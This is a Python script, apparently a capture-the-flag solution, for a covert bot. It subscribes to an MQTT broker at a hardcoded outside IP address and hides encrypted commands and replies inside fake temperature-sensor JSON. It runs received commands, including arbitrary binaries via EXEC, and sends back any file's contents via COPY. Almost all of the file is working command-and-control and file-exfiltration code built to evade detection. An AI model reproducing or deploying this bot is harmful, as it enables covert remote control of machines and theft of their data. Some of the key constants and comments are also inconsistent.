import paho.mqtt.client as mqtt
import json
import subprocess
import os
import time
import base64
import random
import uuid
from cryptography.fernet import Fernet

# --- CONFIGURATION ---
BROKER = "147.32.82.209"
PORT = 1883
TOPIC = "sensors"
# Hardcoded symmetric key (In a real scenario, this would be negotiated or pre-shared securely)
# This key allows the bot and controller to understand each other while ignoring others.
CYPHER_KEY = b'wz7sD8s9s-aaa-secret-key-CHANGE_ME_IF_NEEDED=' 
# Note: Fernet keys must be 32 url-safe base64-encoded bytes. 
# For this CTF, let's generate a consistent one:
# If you change this, change it in the controller too!
KEY = b'2rPvqX8w_secret_key_for_ctf_challenge_123=' 

# Ensure key is valid Fernet length (requires proper padding/generation)
# We will generate a valid key dynamically for this example to ensure it works out of the box
# BUT for the CTF, both scripts must use the EXACT SAME key string.
# Let's use a fixed valid key for this solution:
FIXED_KEY = b'Z7w1p8xR9aB2c3d4E5f6G7h8I9j0kLmN_oPqRsTuVwX='

cipher = Fernet(FIXED_KEY)
BOT_ID = str(uuid.uuid4())[:8]

def encrypt_payload(data):
    """Encrypts data to look like a random token."""
    return cipher.encrypt(data.encode()).decode()

def decrypt_payload(token):
    """Decrypts data. Returns None if decryption fails (message not for us)."""
    try:
        return cipher.decrypt(token.encode()).decode()
    except Exception:
        return None

def generate_cover_traffic(encrypted_data):
    """Wraps the encrypted C&C data inside a fake sensor JSON."""
    return json.dumps({
        "sensor_id": f"temp_sensor_{BOT_ID}",
        "timestamp": time.time(),
        "type": "temperature",
        "value": round(random.uniform(20.0, 30.0), 2),
        "unit": "C",
        "calibration_token": encrypted_data # The hidden payload
    })

def execute_command(cmd_str):
    """Parses and executes the supported commands."""
    parts = cmd_str.split(" ", 1)
    cmd = parts[0].upper()
    arg = parts[1] if len(parts) > 1 else ""

    try:
        if cmd == "PING":
            return f"Bot {BOT_ID} is alive. User: {os.getlogin()}"
        
        elif cmd == "W":
            return subprocess.check_output(['w']).decode()
        
        elif cmd == "LS":
            target_dir = arg if arg else "."
            return subprocess.check_output(['ls', '-la', target_dir]).decode()
        
        elif cmd == "ID":
            return subprocess.check_output(['id']).decode()
        
        elif cmd == "EXEC":
            # Executes a specific binary
            return subprocess.check_output([arg]).decode()
        
        elif cmd == "COPY":
            # Reads a file and returns contents (base64 encoded to handle binaries)
            if os.path.exists(arg):
                with open(arg, "rb") as f:
                    file_content = f.read()
                # We prefix with FILE: to let controller know it's file data
                return "FILE_START:" + base64.b64encode(file_content).decode()
            else:
                return "Error: File not found."
        
        else:
            return "Unknown command"
    except Exception as e:
        return f"Execution Error: {str(e)}"

def on_message(client, userdata, msg):
    try:
        payload = json.loads(msg.payload.decode())
        # Check if this JSON has our specific hidden field
        if "calibration_token" in payload:
            decrypted_cmd = decrypt_payload(payload["calibration_token"])
            
            if decrypted_cmd and decrypted_cmd.startswith("CMD:"):
                # It is a command for us!
                command = decrypted_cmd[4:] # Strip "CMD:" prefix
                print(f"[*] Received hidden command: {command}")
                
                # Execute
                result = execute_command(command)
                
                # Send Response
                response_payload = f"RES:{result}"
                hidden_response = encrypt_payload(response_payload)
                final_json = generate_cover_traffic(hidden_response)
                
                client.publish(TOPIC, final_json)
                print("[*] Sent hidden response.")
                
    except Exception:
        # Ignore malformed JSON or messages that aren't ours
        pass

def start_bot():
    print(f"[*] Bot {BOT_ID} starting...")
    client = mqtt.Client()
    client.on_message = on_message
    client.connect(BROKER, PORT, 60)
    client.subscribe(TOPIC)
    print(f"[*] Subscribed to {TOPIC} on {BROKER}")
    client.loop_forever()

if __name__ == "__main__":
    start_bot()
